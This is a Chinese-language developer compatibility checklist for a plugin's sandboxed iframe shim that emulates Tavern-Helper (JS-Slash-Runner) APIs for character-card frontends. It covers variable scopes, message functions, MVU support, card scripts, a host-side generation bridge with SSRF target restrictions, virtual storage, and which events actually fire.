# 美化前端 · 酒馆助手（Tavern-Helper）兼容性清单

> 面向**写美化前端的人**（人写，或让 AI 写）。本文是 `window.*` / `window.TavernHelper.*`
> 兼容面的**权威清单**：哪些能用、用到什么程度、哪些一定不能用、用了会怎样。
>
> - 实现：`packages/plugin/src/helper.ts`（服务端域操作）+ `packages/tavern-jsr`（iframe shim、事件词汇表、库全局）+ `packages/tavern-frontend-storage`（沙箱 localStorage/sessionStorage/IndexedDB）
> - 决策：[`decisions/2026-10-20-frontend-helper-compat.md`](../../decisions/2026-10-20-frontend-helper-compat.md) · 正则会话写面：[`decisions/2026-10-24-jsr-session-regex-writes.md`](../../decisions/2026-10-24-jsr-session-regex-writes.md)
> - 参考对象：JS-Slash-Runner（Tavern-Helper v4.x，PolyForm NonCommercial）。
>   本文只对齐**可观察行为**；本插件不复刻它的同源无沙箱模型，也没有任何 JSR 源码拷贝。
>
> 图例：✅ 可用 · ⚠️ 可用但语义/范围不同 · ❌ 不提供 · 🧱 结构性不可用（沙箱决定）

---

## 0. 0. 2026-10-24 P0/P1 补齐摘要

这一轮把「能调用」推进到「生成、控制、跨帧和存储真正闭环」：

- **生成**：`TavernHelper.generate` 支持 `should_stream:true`，宿主把 SSE/JSON 增量转成 iframe 事件，最终 Promise 仍返回完整文本；`stopGenerationById` / `stopAllGeneration` 通过宿主 `AbortController` 真正中止。
- **正则写面**：`replaceTavernRegexes` / `updateTavernRegexesWith` 改为**会话级覆盖**，落在 `chats/<角色>/<聊天>.jsonl.scripts.json` 的 `regexScripts`；`getTavernRegexes` / `formatAsTavernRegexedString`、生成/重写/预览、浏览器展示与 AgentTavern 投影读同一份合并集合。
- **事件**：新增 `MESSAGE_SWIPED`、`PRESET_CHANGED`、`GENERATION_STARTED`、`GENERATION_STOPPED`，以及 `STREAM_TOKEN_RECEIVED_INCREMENTALLY/FULLY` 两个 iframe 事件。
- **命令**：`/stop` 现在同时中止 ST 主生成与卡内生成桥；`/regenerate` 在 ST 架构且宿主空闲时走 `generateFor`（AgentTavern 仍显式报错）。
- **跨帧**：新增 `TavernHelper.iframe.self/list/broadcast/emitTo`，宿主按 token 注册表转发事件；`eventEmit` 仍保持 iframe 本地语义。
- **存储**：虚拟 IndexedDB 补 `createIndex`、index 查询与 cursor、`IDBKeyRange`；`extensionSettings` / `chatCompletionSettings` 与音频状态改为沙箱 localStorage 持久。
- **框架面**：`getContext()` 补 `chatMetadata` / `characterNames` / 完整 `getCharacterCardFields()`。

## 0. 0.0 2026-10-23 兼容层升级摘要

这一轮把「名字能对上」推进到「契约能对上」：

- **表面补齐**：`window` 与 `window.TavernHelper` 都安装 JSR 4.11.3 的 179 个公共名（同一函数对象，`getTavernHelperVersion()` 返回 `4.11.3`）；`getTavernVersion()` 返回 `0.0.0`（semver 形状，宿主特性门保持关闭）。
- **同步契约**：`replaceVariables` / `updateVariablesWith` / `insertOrAssignVariables` / `insertVariables` / `deleteVariable` 按 JSR 4.11 同步返回；落盘在后台队列里按序执行，失败弹 error toast。
- **宏**：`substitudeMacros` 变成真正的本地展开（`{{char}}` / `{{user}}` / `{{getvar::}}` / `{{setvar::}}` / `{{random}}` / `{{roll}}` / 时间类 + `registerMacroLike`）；未知宏原样保留。
- **正则**：`getTavernRegexes(option)` 同步返回 ST 形状；`formatAsTavernRegexedString(text, source, destination, option)` 按 JSR 签名同步返回字符串（旧 `(text, placement, option)` 姿势仍兼容）。
- **脚本容器**：右栏「卡脚本」tab 升级为真正的容器——每个脚本一个独立沙箱 iframe，带 `scriptId`/`scriptName`/`scriptInfo`；`getScriptInfo`/`replaceScriptInfo`/`getAllEnabledScriptButtons`/`replaceScriptTrees` 可用，脚本按钮条渲染在容器里并回投给对应 iframe。AgentTavern 的自动运行仍共享「美化前端」文档（不逐脚本隔离），但每段脚本有 per-script scope，身份与按钮归属正确。
- **会话级覆盖**：世界书条目族、`createWorldbook`/`deleteWorldbook`、`replaceWorldbook`、预设与人设写面、脚本树三来源（character/preset/global）、三来源正则脚本全部落在 `chats/<角色>/<聊天>.jsonl.scripts.json` 覆盖层，基础资产只读。
- **只读面补全**：真实预设/人设/角色列表与 `getPreset`、`getPersona`、`getCharData`、`getCharAvatarPath`、`getChatHistoryBrief/Detail`、`RawCharacter`。
- **框架面**：`SillyTavern.getContext().chat` 改为 ST 形状（`mes`/`is_user`/`is_system`/`swipes`）并带 `eventSource`/`eventTypes`；新增 `EjsTemplate`（宿主 `template.render`）。
- **仍然显式失败**：角色卡/基础世界书/预设激活/扩展安装/导入原始资产/host DOM（`retrieveDisplayedMessage`、`refreshOneMessage`）——调用即抛出带原因的 error，不做静默 no-op。

---

## 0. 先读这一段：为什么不能"照抄 JSR 的写法"

JSR 的美化前端跑在**同源、无 sandbox、无 CSP** 的 iframe 里，`window.parent`
上的约 200 个 API 被直接拷进 iframe。本插件的 iframe 是：

```
sandbox="allow-scripts allow-modals allow-forms"   // 无 allow-same-origin
Content-Security-Policy: default-src 'none'; connect-src blob:; frame-src 'none'; form-action 'self' about: blob:
```

> 原生表单只允许落在插件文档内：`form-action` 放行 `'self'` / `about:` / `blob:`，外部 HTTPS `action`/`formaction` 仍在 CSP 与前端 submit guard 两层被拦。

> 设置页的「允许美化前端加载外部资源」可以显式放开 `script-src` / `style-src`
> 的 HTTPS 通配与 `connect-src https: blob:`（默认关闭，见 §3.3 与 §6 的标注）。

因此有一条**结构性的分界线**，任何兼容层都无法绕过：

| 你可能会写 | 在本插件里 |
|---|---|
| `window.parent.document` 的宿主 DOM | 🧱 跨域；facade 只把 `document` 代理到本 iframe 自己的文档，读不到宿主 DOM |
| `fetch()` / `XMLHttpRequest` | 🧱 CSP 默认只放行 `blob:`（卡内素材包生成的本地 URL）；外部网络仍拦截，设置页可显式放行 HTTPS |
| `WebSocket`（`wss:`） | 🧱 CSP 拦截；放行外部资源也只覆盖 `https:`，不含 `wss:` |
| 嵌套 `<iframe src="https://…">` | 🧱 CSP `frame-src 'none'`；同文档 `<iframe srcdoc>` 可用（卡内棋盘/开局界面走这条） |
| `<script src="https://你的服务器/...">` | 🧱 CSP 只放行固定 CDN 白名单（设置页可显式放行任意 HTTPS） |
| `window.parent.SillyTavern` 直读 | 🧱 不存在；用本页的 `SillyTavern.getContext()` |

**所有宿主能力都走一条受校验的通道**：

```
你的前端  ──postMessage({token, op, payload})──▶  宿主插件
   ▲                                                   │
   └────── postMessage({token, id, ok, value}) ◀────────┘
```

- `token` 每个 iframe 独立；`event.source` 与你这个 iframe 不一致的消息直接丢弃。
- **身份由宿主决定**：`character` / `chatId` 取当前会话绑定，你的前端无法指定，
  也无法读到别的聊天。没有绑定（比如在设置面板里预览）时调用会得到
  `this frontend is not bound to a Tavern chat`。
- 每次写入成功后宿主会**重投快照**，所以你后续的同步 getter 读到的是新值。

---

## 1. 可用清单：变量

### 1.1 支持的变量作用域

| `type` | 读 | 写 | 存储位置 | 备注 |
|---|:--:|:--:|---|---|
| `'global'` | ✅ | ✅ | Tavern 状态 `scriptGlobals` | 所有聊天共享；随插件状态持久化 |
| `'chat'` | ✅ | ✅ | 聊天文件 `chat_metadata.variables` | AgentTavern 会话**同时**写 chat 作用域变量存储（见 §1.3） |
| `'message'` | ✅ | ✅ | 楼层的 `variables` 字段 | `message_id` 支持负数深度；越界会报错。读面在楼层没有 `stat_data` 时回退聊天作用域的 `stat_data`（MVU 卡首屏 `getVariables({type:'message'})` 的常见判据），第一次回写会把它物化到该楼层 |
| `'character'` | ✅ | ✅ | 角色变量覆盖层 `state.json` 的 `characterVariables` | 读面优先覆盖层，其次角色卡 `extensions.variables`；写面只落覆盖层，角色卡文件保持只读。删除 `characterVariables[角色名]` 即回到卡原版 |
| `'preset'` | ⚠️ | ❌ | 当前预设的 `extensions.tavern_helper.variables`（只读） | 写面抛错：预设是面板资产；读面返回当前激活预设的变量树 |
| `'script'` | ✅ | ✅ | 会话脚本树覆盖层的 `scriptVariables[scriptId]` | 只有脚本容器 iframe 有 `scriptId`；消息 iframe 调用会同步抛错。写面按聊天持久化 |
| `'extension'` | ❌ | ❌ | — | 抛 `unsupported variable scope 'extension'` |

不支持的作用域**同步抛错**，不是静默返回 `{}`——这样你在控制台能立刻看见。

### 1.2 函数表

| 函数 | 状态 | 语义与差异 |
|---|:--:|---|
| `getVariables(option)` | ✅ | 同步返回**快照副本**（你随便改不会影响宿主）。缺省 `{type:'chat'}` |
| `getAllVariables()` | ✅ | 同步返回当前生效的合并变量表：`global` ← `character` ← `script` ← `chat` ←（消息 iframe 才有的）逐楼变量；`stat_data` 可直接在顶层读到。`Mvu.getAllVariables()` 同义 |
| `replaceVariables(vars, option?)` | ✅ | 整表替换，**同步返回 `void`**（JSR 4.11 契约）。落盘在后台按序执行，失败弹 error toast。缺省 `{type:'chat'}` |
| `updateVariablesWith(fn, option?)` | ✅ | `fn` 同步时**同步返回新表**；`fn` 返回 Promise 时返回 Promise。收到的是副本 |
| `insertOrAssignVariables(vars, option?)` | ✅ | 顶层键合并（浅合并，与 JSR 一致），同步返回新表 |
| `insertVariables(vars, option?)` | ✅ | 只补缺失的顶层键，同步返回新表 |
| `deleteVariable(path, option?)` | ✅ | 点分路径删除，**同步返回** `{variables, delete_occurred}` |
| `registerVariableSchema` | ⚠️ | 接受并保存 schema，仅供本 iframe 的变量管理器读取；真正的结构守卫仍是服务端 MVU `$schema` |

```js
// 聊天变量
const vars = getVariables({ type: 'chat' });
if ((vars.好感度 ?? 0) < 60) {
  await replaceVariables({ ...vars, 好感度: 60 }, { type: 'chat' });
}

// 最新楼层变量
const stage = getVariables({ type: 'message', message_id: -1 }).阶段;

// 全局变量（lodash 已内置）
const globals = getVariables({ type: 'global' });
if (_.has(globals, '图鉴.已解锁')) { /* ... */ }
```

### 1.3 AgentTavern 会话的"双写"，以及它会带来什么

AgentTavern 架构下，聊天变量有**两个读者**：

1. `chat_metadata.variables` —— ST 兼容的展示树（`$` 前缀键也在这里）；
2. chat 作用域变量存储 —— MVU 状态栏、`variable_*` Agent 工具、模板渲染的权威源。

你调用 `replaceVariables({type:'chat'})` 时，宿主会把两份一起更新：

- `$` 开头的键**只**写展示树（这是 JSR 的约定：`$` 前缀不进提示词）；
- 其余能通过变量名规则（字母/数字/`_.-`，≤64 字符）的**叶子**写进 chat 作用域；
- 之前存在、这次没出现的 chat 作用域变量会被删除（整表替换语义）。

所以你**不需要**为了 MVU 再写一遍；也不要指望"只改展示树、不动 MVU"。

---

## 2. 可用清单：楼层消息

### 2.1 消息形状

```ts
type ChatMessage = {
  message_id: number
  name: string
  role: 'system' | 'assistant' | 'user'
  is_hidden: boolean
  message: string        // 正文
  data: Record<string, any>   // 楼层变量（MVU/前端共用；注意 JSR 也叫楼层变量）
  extra: Record<string, any>  // 其它附加数据（含 reasoning 等）
}
```

`include_swipes: true` 时额外有：

```ts
type ChatMessageSwiped = ChatMessage & {
  swipe_id: number
  swipes: string[]
  swipes_data: Record<string, any>[]
  swipes_info: Record<string, any>[]
}
```

### 2.2 函数表

| 函数 | 状态 | 语义与差异 |
|---|:--:|---|
| `getChatMessages(range, option?)` | ✅ | `range`：`10` / `'10'` / `-1` / `'0-10'` / `'0-{{lastMessageId}}'`。返回按 `message_id` 升序。每条的 `data.stat_data` 是**该楼层**的 MVU 快照（Agent 模式由投影器写入；ST 模式回退聊天变量） |
| `getLastMessageId()` | ✅ | 同步，最新楼层号；空聊天为 `-1` |
| `getCurrentMessageId()` | ✅ | 当前 iframe 所属楼层号；侧栏 / MVU 状态模板为 `-1`（最新） |
| `setChatMessages(list, option?)` | ✅ | 可改 `message` / `name` / `role` / `is_hidden` / `data` / `extra` / `swipes` / `swipe_id` / `swipes_info` |
| `setChatMessage(message, option?)` | ✅ | 对象式；等价于单条 `setChatMessages` |
| `setChatMessage(text, message_id, option?)` | ✅ | 旧版三段式（部分卡用它切第二个开场白）：`text` 写入指定楼层的当前 `swipe_id` 槽并选中；`option.swipe_id` 会提升到消息更新 |
| `createChatMessages(list, option?)` | ✅ | `insert_before`（或旧名 `insert_at`）；`'end'` 或数字（支持负数） |
| `deleteChatMessages(ids, option?)` | ✅ | 支持负数；重复 id 会去重；返回后快照已同步 |
| `rotateChatMessages(begin, middle, end)` | ✅ | `[begin,middle)` 与 `[middle,end)` 两段交换；要求 `begin <= middle <= end`，越界会报错 |

`option.refresh` 会被接收但**不做任何事**：本插件的段落渲染由宿主驱动，
你的前端无法强制别的楼层重新渲染。改了当前楼层数据后，请自己重绘。

```js
// 读出全部楼层，按角色过滤
const messages = getChatMessages('0-{{lastMessageId}}', { role: 'assistant' });

// 修改最新楼层的变量（不重绘）
const last = getChatMessages(-1)[0];
last.data.心情 = '紧张';
await setChatMessages([{ message_id: last.message_id, data: last.data }], { refresh: 'none' });
```

**整份写盘的成本**：楼层写走 `saveChat`（CAS + 整文件重写）。楼层变量高频变化时，
优先用 `replaceVariables({type:'chat'})` 或批量一次 `setChatMessages`，不要每帧写。

### 2.3 MVU / MagVarUpdate 兼容面（2026-10-21）

使用 MagVarUpdate 的卡（世界书里有 `<UpdateVariable>` / `<JSONPatch>`，或卡内
`extensions.tavern_helper.scripts` 引 `MagVarUpdate` / `registerMvuSchema`）可以
直接调用 `Mvu.*`：

| 函数 | 状态 | 语义 |
|---|---|---|
| `Mvu.getMvuData(option?)` | ✅ | 同步返回 `{ stat_data }`。`option.type` 支持 `'message'` / `'chat'`；message 缺 `stat_data` 时回落聊天树 |
| `Mvu.replaceMvuData(data, option?)` | ✅ | 写穿目标楼层 + 聊天权威变量树（`chat_metadata.variables.stat_data`），并镜像 chat 作用域；成功后宿主重投快照（其它 iframe 同步看到新值）；失败会在前端弹「变量写入失败」toast |
| `Mvu.events.VARIABLE_UPDATE_ENDED` | ✅ | 本 iframe 内的 `document` 自定义事件，`detail.stat_data` 是写后快照；GM/状态栏按钮改值后即时重绘 |
| `Mvu.events.VARIABLE_UPDATE_STARTED` / `VARIABLE_UPDATE_FAILED` | ⚠️ | 常量存在；生成循环由宿主掌握，这两个事件不会由宿主主动触发 |
| `Mvu.isDuringGenerating()` | ⚠️ | 恒 `false`；前端无法观测宿主 turn 状态 |

Agent 模式的 MVU 写入由插件完成：投影器解析模型回复末尾的 `<UpdateVariable>`，
应用宽松 JSON Patch（`replace` / `insert` / `delta` / `remove`，自动补中间对象，
`当前/最大` 条 clamp），把结果写入聊天变量与楼层 `variables.stat_data`。卡内
`StatusPlaceHolderImpl` 会由投影器补上，展示层正则再把它换成状态栏 HTML。
**Zod schema 不执行**：派生值 / enum 拒绝 / 卡自定义 clamp 仍以卡内脚本语义为准；
插件只做通用数值条 clamp 与结构兜底。

`toastr` 也内置了最小实现（`info` / `success` / `warning` / `error` / `clear`），
卡里的提示不会因为缺少全局而中断。`window.parent` / `window.top` 在注入前被
改写到同页 facade：`window.parent.document.querySelector('#send_textarea')`
写入宿主可见输入框，`#send_but` 尽力触发发送（找不到宿主 composer 时显式报错）。
`window.parent.Mvu`、`.toastr`、`.SillyTavern`、`.TavernHelper` 走同一 facade。
`localStorage` / `sessionStorage` 在沙箱里是 iframe 内存实现（页面重载即失）——
创角表单的自动保存/签名恢复因此不会因 `SecurityError` 中断。

**脚本容器（2026-10-23 升级）**：卡内 `extensions.tavern_helper.scripts` 的脚本树
（JSR 的脚本容器 / 按钮 / 常驻悬浮面板）不在消息渲染路径里。插件的 iframe
只承载「随消息重发的 HTML」；脚本树由右栏 **「卡脚本」tab** 管理：

- 列表显示全部脚本（含卡内禁用的，禁用项标注且不可运行）；默认没有任何自动执行；
- 点「运行」后，该脚本被包成完整 HTML 文档，**在自己的沙箱 `FrontendFrame` 里执行**
  （一个脚本一个 iframe），带 `scriptId`/`scriptName`/`scriptInfo`；切换聊天/角色立即停止并清空；
- 手动模式一次运行一份；ST 的 `cardScriptsAutoRun` 按脚本逐个 iframe 自动运行；
  AgentTavern 的自动运行仍注入「美化前端」同一个文档，每段脚本带 per-script
  scope（身份/按钮），**不提供逐脚本隔离**；
- 脚本通过 `replaceScriptButtons` 上报的按钮会渲染在容器里的按钮条，点击按
  `getButtonEvent(name)` 的 id 回投给对应 iframe（`eventOnButton` 可接）；
- 脚本的 `getScriptInfo`/`replaceScriptInfo` 与按钮列表回写到会话脚本树副本。

因此需要常驻悬浮面板的卡（例如 16 万字符的 GM 面板）默认仍需手动点一次「运行」；
开启 `cardScriptsAutoRun` 后 AgentTavern 会把脚本自动注入「美化前端」的同一个
iframe（ST 仍注入「卡脚本」tab），GM 面板的 `window.top.document` /
`getCharWorldbookNames` / `updateWorldbookWith` 都在兼容面内（见 §4）。详见
[`decisions/2026-10-21-card-scripts-host.md`](../../decisions/2026-10-21-card-scripts-host.md)。

**脚本树会按聊天持久化（2026-10-21 追加）**：`getScriptTrees` /
`updateScriptTreesWith` 读写的是**会话脚本树副本**
（`chats/<角色>/<聊天>.jsonl.scripts.json`），不是角色卡文件：

- `updateScriptTreesWith(fn)` 先经 helper `scripts.put` 落盘，成功后才更新内存树并
  发布 `mg-zod-ready`；落盘失败会拒绝并保留旧树，GM 面板不会把半成品当成功；
- 刷新页面 / 重开卡脚本 tab 后，`snapshot` 带回副本，`getScriptTrees` 从副本起步；
- 副本只保存**脚本源码**，不回写角色卡、不影响别的聊天；服务端 MVU **仍不执行
  Zod schema**（派生值 / enum 拒绝等语义不会因此生效）；
- 回退入口是卡脚本 tab 的「重置卡脚本」→ `scripts.reset`。

helper RPC（供 iframe 内部使用，不是 `window.*` 公共 API）：

| op | 载荷 | 语义 |
|---|---|---|
| `scripts.get` | 无 | 返回 `{ scriptTrees }`；无副本为 `null`；要求 `chatId` |
| `scripts.put` | `{ scriptTrees }` | 覆盖本聊天副本；校验数组与每项对象；要求 `chatId` |
| `scripts.reset` | 无 | 删除本聊天副本，返回 `{ reset: true }`；要求 `chatId` |

**自动运行开关（2026-10-21 追加，同日第二次修订）**：设置页 `cardScriptsAutoRun`
**默认关闭**。开启后：

- **AgentTavern**：进入/切入酒馆聊天自动打开「美化前端」tab（不是「卡脚本」），
  把卡内全部启用脚本按脚本树顺序注入**最新一条美化楼层里文档长度最大的完整
  HTML**（同长度取最后一个；行动栏小框不抢宿主）所在的同一个沙箱文档
  （每份脚本一个独立的 `<script type="module">` 块）。脚本的
  `window.top.document.body` 就是这份美化前端文档——悬浮球 / GM 面板直接叠在
  美化前端上，与前端共享 DOM、主题与 helper 通道；该楼层没有 HTML 时给脚本一个
  独立画布（720px 起步）。每段脚本在模块顶部绑定 `window.__dshTavernScriptScope`
  返回的 per-script scope：裸调用 `getScriptId` / `getScriptName` /
  `getScriptInfo` / `replaceScriptInfo`、按钮 API 与 `{ type: 'script' }` 变量
  读写都落到自己的脚本节点；脚本按钮由「美化前端」tab 渲染并回投。显式
  `window.*` / `TavernHelper.*` 调用仍是共享面，`window.getScriptId()` 返回
  共享占位 id。
- **ST**：消息正文内联渲染，右栏没有第二份前端；自动运行仍在「卡脚本」tab，
  按脚本逐个沙箱 iframe 自动执行；按钮条在该 tab 内。
- **AgentTavern 自动运行是共享模式**：脚本共享同一 iframe 的 `window` /
  `document` / 全局变量与事件总线——不是 JSR 的隔离脚本容器，脚本之间的冲突
  由卡作者负责；容器 tab 的逐脚本隔离只用于手动运行与 ST 自动运行；

- 脚本仍拥有当前聊天的变量、消息、会话世界书副本与会话脚本树副本写权限，
  只对信任的卡开启；
- AgentTavern 下「卡脚本」tab 不再重复自动运行，只保留列表、重置与手动入口
  （自动运行开启时手动运行禁用），并提供「打开美化前端」入口；
- 「美化前端」tab 内可「停止自动运行」（只停当前 iframe，不改设置）；出现新的
  美化楼层时整份文档重建，脚本随之重启。ST 的「停止自动运行」仍在卡脚本 tab；
- 「重置卡脚本」会同时停止 AgentTavern 的自动运行（跨 tab 窗口事件），避免
  iframe 继续跑已经被重置的旧源码。

### 2.4 生成桥：`TavernHelper.generate` / `getModelList`（2026-10-22）

JSR 卡可以带自己的 OpenAI 兼容 API 源（URL + Key + 模型），并在前端调用
`TavernHelper.generate`。本插件由 **Node 宿主侧**代发请求，iframe 只拿最终文本：

> 调用期间 iframe 右下角常驻「SoulMojito正在处理生成请求…」，第二行显示模型与输入字符数；请求结束会更新为成功/失败、耗时和错误信息。卡不需要自己实现等待提示。

| 函数 | 状态 | 语义 |
|---|---|---|
| `getModelList({apiurl, key})` | ✅ | 宿主 `GET <apiurl>/models`，返回去重排序后的模型 id 数组。API Key 只进 outbound `Authorization`，不回传、不落盘、不写日志 |
| `generate(config)` | ✅ | `POST <apiurl>/chat/completions`，默认返回最终文本；`should_stream:true` 时宿主转发 SSE/JSON 增量（`iframe_events.STREAM_TOKEN_RECEIVED_INCREMENTALLY` / `..._FULLY`），最终 `Promise` 仍解析为完整文本。支持 `custom_api` / `user_input` / `injects` / `overrides.chat_history.prompts`；`should_scan:true` 的 scan-only inject（`position:"none"`）会先按当前聊天世界书（会话副本优先）扫描并注入命中条目 |
| `generateRaw(config)` | ⚠️ | `generate` 的别名；没有 JSR 的 raw 注入细节 |
| `stopGenerationById(id)` / `stopAllGeneration()` | ✅ | 通过 `generate.stop` / `generate.stop-all` 中止宿主侧请求，返回 `Promise<boolean>`；`/stop` 也会同时中止 ST 主生成 |
| `getModelList` 的 URL 规则 | — | 必须是无 query/hash 的 base URL；`https://`，或 `http://` 仅限部署显式声明的 loopback 代理（见「目标地址策略」）；URL 内不能带账号密码 |
| 目标地址策略 | — | **loopback 默认拒绝**：只有部署方设置 `DSH_SOULMOJITO_FRONTEND_LOOPBACK_ORIGIN`（精确 origin，如 `http://127.0.0.1:8181`）后，该 origin 才可达；卡自己无法开启，也到不了其它本地端口。其它目标必须是 `https://`。拒绝 RFC1918、link-local、unique-local、CGNAT、`0.0.0.0`、组播/保留/文档地址及其 IPv4-mapped / NAT64 形式，也拒绝云元数据主机名、单标签主机名和 `.local` / `.internal` / `.home.arpa` 等私有用途域名。拒绝是结构化的 `TAVERN_FRONTEND_TARGET_BLOCKED`（含 `reason` 与 `host`），不会改连其它端点 |
| 请求上限 | — | 180s 超时、8MB 响应、2M 字符提示词、256 条消息；错误信息会 redact API Key |

生成成功后 shim 还会在 iframe 内派发 `iframe_events.GENERATION_ENDED`
（参数 `(text, generationId)`）与 `tavern_events.CHAT_COMPLETION_SETTINGS_READY`，
卡前端用它记录请求/响应；`tavern_events.GENERATION_ENDED` 不会伪造（没有真实楼层
写入时发它只会让卡去读一个不存在的楼层）。

流式请求的 `CHAT_COMPLETION_SETTINGS_READY` 里 `stream` 为 `true`；宿主在请求开始、
每个增量、最终文本和停止时分别派发 `GENERATION_STARTED`、`STREAM_TOKEN_RECEIVED_INCREMENTALLY`、
`STREAM_TOKEN_RECEIVED_FULLY`、`GENERATION_STOPPED`。停止接口返回 `Promise<boolean>`；
句柄不存在时返回 `false`，不会伪报成功。

> 卡内的 API Key 存在卡自己的 localStorage 里（通常是 WebCrypto 密文）。插件只
> 在这一次 RPC 中把它转发给宿主，宿主用完即弃；不会进入 snapshot、state.json、
> 管理面板或错误消息。

> **loopback 例外改为部署级显式声明**：卡的 API 源来自不可信前端，所以 loopback
> 默认整体拒绝——卡自带 URL 也带 key，若能指向任意本地端口，就等于把宿主变成一个
> 可读回响应的本地探测器。部署方需要本地推理服务（只监听 loopback 的隧道/反向代理）
> 时，在启动插件的环境里设置 `DSH_SOULMOJITO_FRONTEND_LOOPBACK_ORIGIN=<精确 origin>`
> （如 `http://127.0.0.1:8181`）；只有该 origin 可达，卡无法自行开启，也到不了
> 其它本地端口。开关不落 `state.json`、不在面板暴露，每次请求重新读取，不给
> 「SSRF 代理」留长期可开启的持久入口。

### 2.5 沙箱存储：localStorage 与虚拟 IndexedDB（2026-10-22）

沙箱 iframe 没有同源存储，原生 `localStorage` / `indexedDB` 会抛
`SecurityError`。shim 提供两条 **插件宿主侧** 的持久化通道：

- `localStorage`：**按角色持久**。`FrontendFrame` 构建 srcdoc 前从
  `GET /api/dsh-soulmojito/frontend/storage?character=…` 取回键值表并同步播种；
  `setItem/removeItem/clear` 200ms 合并后经 helper `storage.set` 写回
  `state.json` 的 `frontendStorage`（上限 512KB/角色）。刷新页面/重开聊天后设置
  仍在。
- `sessionStorage`：iframe 内存实现，页面重载即失（与 JSR 的 per-tab 语义近似，
  但不跨文档）。
- `indexedDB`：**虚拟 IndexedDB**。`indexedDB.open` / `createObjectStore` /
  `transaction` / `objectStore().get/put/delete/clear/getAll/getAllKeys` /
  `deleteDatabase` 由 shim 经宿主 RPC 转发，记录体走 `frontend/idb/put|get`
  二进制路由，按角色落在 `$DSH_HOME/soulmojito/frontend-idb/`（名字与 key 均
  SHA-256 后落盘）。单条上限 1GB、单角色上限 2GB；写入先写临时文件再原子
  rename。卡把数百 MB 级资源包缓存到 IndexedDB 后，刷新/重开聊天不会重新下载。
  两种记录形态共用同一通道：带 `bytes: ArrayBuffer` 的二进制记录（资源包缓存）
  原样落盘；普通对象记录（例如把聊天历史存成普通行的前端）按 JSON 编码后落盘，
  `get` / `getAll` 自动解码回原对象，`put` 的 key 支持显式第二参数或 `keyPath`。
  支持范围：单 object store 的 keyPath、get/put/delete/clear/getAll/getAllKeys、
  `createIndex`、`index.get/getAll/getAllKeys/count`、`objectStore.openCursor`、
  `index.openCursor/openKeyCursor`、`IDBKeyRange.only/lowerBound/upperBound/bound`、
  `deleteDatabase`。索引描述随 store 元数据落盘，刷新后 `open` 能恢复。
  **不支持**：`unique`/`multiEntry` 的写入约束、`index.delete`、`cursor.update`
  （`cursor.delete` 可用）、多 store 复合事务的原子性；这些缺口不会被伪装成成功。
  `localStorage` 的内容也不会进入真实浏览器存储，卡无法借此读取宿主 Cookie 或
  别的角色数据。

---

## 3. 可用清单：事件

### 3.1 函数表

| 函数 | 状态 | 说明 |
|---|:--:|---|
| `eventOn(type, fn)` | ✅ | 返回 `{ stop }`；同类型重复注册幂等（Set 语义） |
| `eventOnce(type, fn)` | ✅ | 触发一次后自摘 |
| `eventEmit(type, ...args)` | ⚠️ | 只在本 iframe 内广播，**不跨前端、不跨 iframe、不通知宿主** |
| `eventEmitAndWait(type, ...args)` | ⚠️ | 同上；返回同步结果，不是 Promise |
| `eventMakeFirst(type, fn)` | ✅ | 调整本 iframe 内的执行顺序 |
| `eventMakeLast(type, fn)` | ✅ | 同上 |
| `eventRemoveListener(type, fn)` | ✅ | |
| `eventClearEvent(type)` | ✅ | |
| `eventClearListener(fn)` | ✅ | |
| `eventClearAll()` | ✅ | iframe `pagehide` 时自动执行（无需手动） |
| `eventOnButton` | ⚠️ | 只是 `eventOn` 别名；本插件没有快速回复栏，按钮事件不会自己发生 |

### 3.2 真正会到达的事件（关键）

本插件没有 SillyTavern 的事件总线，事件由**快照比对**推导。**只有下表这些会真的触发**：

| 常量 | 事件名 | 何时触发 | 回调参数 |
|---|---|---|---|
| `tavern_events.APP_READY` | `app_ready` | iframe 首次拿到快照 | 无 |
| `tavern_events.MESSAGE_SENT` | `message_sent` | 出现新的**用户**楼层 | `(message_id)` |
| `tavern_events.MESSAGE_RECEIVED` | `message_received` | 出现新的**非用户**楼层 | `(message_id)` |
| `tavern_events.MESSAGE_EDITED` | `message_edited` | 已有楼层正文或发言人变化 | `(message_id)` |
| `tavern_events.MESSAGE_SWIPED` | `message_swiped` | 楼层 `swipe_id` 或 `swipes` 数量变化 | `(message_id)` |
| `tavern_events.MESSAGE_SWIPE_DELETED` | `message_swipe_deleted` | 某楼 `swipes` 数量**减少**（切换/新增不发） | `(message_id)` |
| `tavern_events.MESSAGE_UPDATED` | `message_updated` | 正文与发言人都未变，但 `is_hidden`/`role`/`extra`/`data` 变化（与 `MESSAGE_EDITED` 互斥） | `(message_id)` |
| `tavern_events.MESSAGE_DELETED` | `message_deleted` | 楼层消失 | `(第一个被删的 message_id)` |
| `tavern_events.CHAT_CHANGED` | `chat_id_changed` | 绑定的聊天切换 | `(chatId)` |
| `tavern_events.PRESET_CHANGED` | `preset_changed` | 快照里的激活预设变化 | `(presetName)` |
| `tavern_events.WORLD_INFO_ACTIVATED` | `world_info_activated` | 最近一轮 ST 生成的扫描轨迹 seq 变化 | `(entries[])`；条目含 world/name/matchedKeys/position/depth/reason |
| `tavern_events.GENERATION_STARTED` | `generation_started` | `TavernHelper.generate` 请求开始 | `(generationId)` |
| `tavern_events.GENERATION_STOPPED` | `generation_stopped` | `stopGenerationById` / `stopAllGeneration` / `/stop` 中止 | `(generationId)` |
| `iframe_events.MESSAGE_IFRAME_RENDER_STARTED` | `message_iframe_render_started` | 本 iframe 挂载 | `(token)` |
| `iframe_events.MESSAGE_IFRAME_RENDER_ENDED` | `message_iframe_render_ended` | 本 iframe 卸载 | `(token)` |
| `iframe_events.GENERATION_ENDED` | `js_generation_ended` | `TavernHelper.generate` 成功返回后 | `(text, generationId)` |
| `iframe_events.STREAM_TOKEN_RECEIVED_INCREMENTALLY` | `js_stream_token_received_incrementally` | `should_stream:true` 的每个增量 | `(delta, generationId)` |
| `iframe_events.STREAM_TOKEN_RECEIVED_FULLY` | `js_stream_token_received_fully` | 流式请求结束 | `(text, generationId)` |
| `tavern_events.STREAM_TOKEN_RECEIVED` | `stream_token_received` | 快照比对发现**新/改**的非用户楼层 | `(最终正文, 楼层 id)`；只发一次最终文本，不是增量 token |
| `tavern_events.CHARACTER_MESSAGE_RENDERED` | `character_message_rendered` | 同上 | `(楼层 id, 'normal')` |
| `tavern_events.USER_MESSAGE_RENDERED` | `user_message_rendered` | 新/改用户楼层 | `(楼层 id)` |
| `tavern_events.CHAT_COMPLETION_SETTINGS_READY` | `chat_completion_settings_ready` | `TavernHelper.generate` 发起前 | `({ model, messages, stream })`；`stream` 跟随 `should_stream`，供卡记录请求，不是宿主生成循环 |

